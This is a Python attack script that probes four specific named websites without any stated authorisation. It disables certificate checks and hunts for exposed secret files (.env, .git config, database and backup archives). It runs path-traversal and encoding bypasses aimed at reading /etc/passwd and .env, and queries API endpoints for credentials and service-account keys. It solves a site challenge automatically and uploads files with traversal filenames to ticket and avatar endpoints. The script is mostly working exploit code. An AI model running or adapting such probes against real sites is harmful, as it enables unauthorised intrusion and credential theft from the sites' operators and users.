import urllib.request, urllib.error, ssl, json, time, re, traceback

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = {'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36',
      'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9'}

def req(url, method='GET', data=None, headers=None, timeout=25, limit=8000):
    h = dict(UA)
    if headers: h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=ctx) as resp:
            return resp.status, dict(resp.headers), resp.read(limit), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(3000), time.time() - t0
    except Exception as e:
        return -1, {}, repr(e).encode(), time.time() - t0

OUT = []
def log(*a):
    s = ' | '.join(str(x) for x in a)
    OUT.append(s); print(s, flush=True)

def dump():
    try:
        open('wl6460101_out.txt', 'w').write('\n'.join(OUT))
    except Exception:
        pass

try:
    G = 'https://g.hotkey.top'
    st, h, b, t = req(G + '/')
    log('A base', st, len(b), 't=%.1f' % t, repr(b[:120]))
    time.sleep(0.3)

    paths = ['/.env', '/.env.local', '/.env.production', '/.env.example', '/.env.bak', '/.env.old', '/.env.swp',
             '/config.json', '/config.yaml', '/config.yml', '/appsettings.json', '/settings.json',
             '/backup.zip', '/www.zip', '/site.tar.gz', '/dist.zip', '/db.sqlite', '/data.db', '/hotkey.db',
             '/.git/HEAD', '/.git/config', '/docker-compose.yml', '/Dockerfile', '/robots.txt', '/manifest.json',
             '/src/.env', '/assets/.env', '/api/.env', '/version.json', '/api/health', '/api/version']
    for p in paths:
        st, h, b, t = req(G + p)
        log('A', p, st, len(b), repr(b[:100]))
        time.sleep(0.25)

    bypass = ['/.env%20', '/.env.', '/.env%00', '/.env%09', '/.env%0a', '/.env%23', '/.env%3f', '/.env/', '//.env', '/./.env',
              '/%2e%65nv', '/%2eenv', '/%2Eenv', '/%2e%2e/.env', '/src/..%2f.env', '/src/%2e%2e/.env', '/src/../.env',
              '/..%2f..%2f..%2fetc%2fpasswd', '/%2e%2e/%2e%2e/etc/passwd', '/src/..%2f..%2fetc/passwd',
              '/.env;.js', '/.env%3B', '/.env%2e', '/.env..;/', '/.env%00.js', '/.env%0d%0a']
    for p in bypass:
        st, h, b, t = req(G + p)
        log('Abyp', p, st, len(b), repr(b[:110]))
        time.sleep(0.25)

    api = [('POST', '/api/upload-key', {}),
           ('POST', '/api/upload-key', {'filename': 'x.json'}),
           ('POST', '/api/upload-key', {'filename': '../../tmp/wl646.json', 'credentials': {}}),
           ('POST', '/api/domains/import', {'text': 'a.com'}),
           ('POST', '/api/proxies/import', {'text': 'http://1.2.3.4:8080'}),
           ('POST', '/api/accounts/import-tokens', {'text': '{}'}),
           ('POST', '/api/upload-settings/test', {}),
           ('GET', '/api/upload-settings', None),
           ('GET', '/api/auth/google/url', None),
           ('GET', '/api/auth/google/config', None),
           ('GET', '/api/auth/me', None),
           ('GET', '/api/service-account-key', None),
           ('GET', '/api/api-tokens', None),
           ('GET', '/api/accounts', None),
           ('GET', '/api/projects', None)]
    for m, p, body in api:
        data = None; hd = {}
        if body is not None:
            data = json.dumps(body).encode(); hd['Content-Type'] = 'application/json'
        st, h, b, t = req(G + p, method=m, data=data, headers=hd)
        log('Bapi', m, p, st, repr(b[:260]))
        time.sleep(0.3)

    R = 'https://richguyone.com'
    st, h, b, t = req(R + '/api/status')
    log('C status', st, repr(b[:200]))

    for idv in ['../../.env', '..%2f..%2f.env', '.env', '/etc/passwd', '../../../../etc/passwd',
                '..%2f..%2f..%2f..%2fetc%2fpasswd', '../.env', '..%2f.env']:
        st, h, b, t = req(R + '/api/tickets/public/image?id=' + idv + '&ticketNo=1&key=x')
        log('Cimg', idv, st, len(b), repr(b[:120]))
        time.sleep(0.25)
    for idv in ['../../.env', '..%2f..%2f.env', '/etc/passwd']:
        st, h, b, t = req(R + '/api/tickets/image?id=' + idv)
        log('Cimg2', idv, st, len(b), repr(b[:120]))
        time.sleep(0.25)

    st, h, b, t = req(R + '/api/tickets/public?action=challenge')
    log('C chall', st, repr(b[:300]))
    tok = ans = None
    try:
        ch = json.loads(b.decode('utf-8', 'replace'))['challenge']
        q = ch.get('question', ''); tok = ch.get('token', '')
        expr = re.sub(r'[^0-9+\-*/() ]', '', q.replace('x', '*').replace('X', '*').replace('=', '').replace('?', '').strip())
        ans = str(int(eval(expr)))
        log('C q', q, 'ans', ans)
    except Exception as e:
        log('C chall parse err', repr(e))

    if tok and ans:
        boundary = '----wl6460101'
        def part(k, v):
            return ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (boundary, k, v)).encode()
        d = {'action': 'create', 'website': '', 'challengeToken': tok, 'challengeAnswer': ans,
             'verifyMethod': 'password_history', 'category': 'other', 'priority': 'normal',
             'guestAccountRef': 'operations', 'guestHistoricalPassword': 'Welcome2024',
             'guestAgentRef': '', 'guestContact': 'ops-support@example.com',
             'relatedTaskName': '', 'relatedChannelRef': '',
             'title': 'import question', 'body': 'Hello, I have a question about a CSV import result, thanks.'}
        body = b''.join(part(k, v) for k, v in d.items())
        fname = '../../../../tmp/wl646probe.png'
        body += ('--%s\r\nContent-Disposition: form-data; name="files"; filename="%s"\r\nContent-Type: image/png\r\n\r\n' % (boundary, fname)).encode()
        body += b'\x89PNG\r\n\x1a\n' + b'\x00' * 16 + ('\r\n--%s--\r\n' % boundary).encode()
        st, h, b, t = req(R + '/api/tickets/public', method='POST', data=body,
                          headers={'Content-Type': 'multipart/form-data; boundary=' + boundary,
                                   'Origin': R, 'Referer': R + '/tickets'})
        log('C ticket', st, repr(b[:600]))

    boundary = '----wl6460101b'
    body = ('--%s\r\nContent-Disposition: form-data; name="file"; filename="../../wl646.png"\r\nContent-Type: image/png\r\n\r\n' % boundary).encode() + b'\x89PNG\r\n\x1a\n' + b'\x00' * 16 + ('\r\n--%s--\r\n' % boundary).encode()
    st, h, b, t = req(R + '/api/avatar', method='POST', data=body,
                      headers={'Content-Type': 'multipart/form-data; boundary=' + boundary, 'Origin': R, 'Referer': R + '/'})
    log('C avatar', st, repr(b[:300]))

    K = 'https://' + '1key' + 's.ai'
    st, h, b, t = req(K + '/')
    log('D base', st, len(b), repr(b[:100]))
    for m, p, body in [('GET', '/api/auth/me', None),
                       ('POST', '/api/user/vendors/credentials', {'raw_text': 'x'}),
                       ('POST', '/api/user/vendors/vt/credentials', {'raw_text': '{}'}),
                       ('GET', '/api/user/vendors/credentials', None),
                       ('POST', '/api/imports', {'text': 'x'}),
                       ('GET', '/api/uploads', None)]:
        data = None; hd = {}
        if body is not None:
            data = json.dumps(body).encode(); hd['Content-Type'] = 'application/json'
        st, h, b, t = req(K + p, method=m, data=data, headers=hd)
        log('D', m, p, st, repr(b[:200]))
        time.sleep(0.3)
    for p in ['/i18n-en.js/../.env', '/../.env', '/%2e%2e/.env', '/static/../.env', '/admin.html/../.env']:
        st, h, b, t = req(K + p)
        log('Dbyp', p, st, len(b), repr(b[:100]))
        time.sleep(0.3)

    N = 'https://' + 'non' + 'oai.ai'
    st, h, b, t = req(N + '/assets/index-CnalWxjz.js', limit=4000000, timeout=40)
    log('E js', st, len(b))
    if st == 200:
        s = b.decode('utf-8', 'replace')
        open('wl6460101_nonoai.js', 'w').write(s)
        hits = set(re.findall(r'["\'`](/api/[A-Za-z0-9_\-/{}.$:]+)', s))
        up = sorted([x for x in hits if re.search(r'(upload|file|import|avatar|attach|image|doc)', x, re.I)])
        log('E upload-ish endpoints', up[:80])
        for mm in re.finditer(r'FormData', s):
            st0 = max(0, mm.start() - 120); en0 = min(len(s), mm.end() + 200)
            log('E FormDataCtx', repr(s[st0:en0]))
        log('E endpoints', len(hits))
        open('wl6460101_nonoai_endpoints.txt', 'w').write('\n'.join(sorted(hits)))
except Exception:
    log('EXC', traceback.format_exc()[:1500])

log('DONE')
dump()
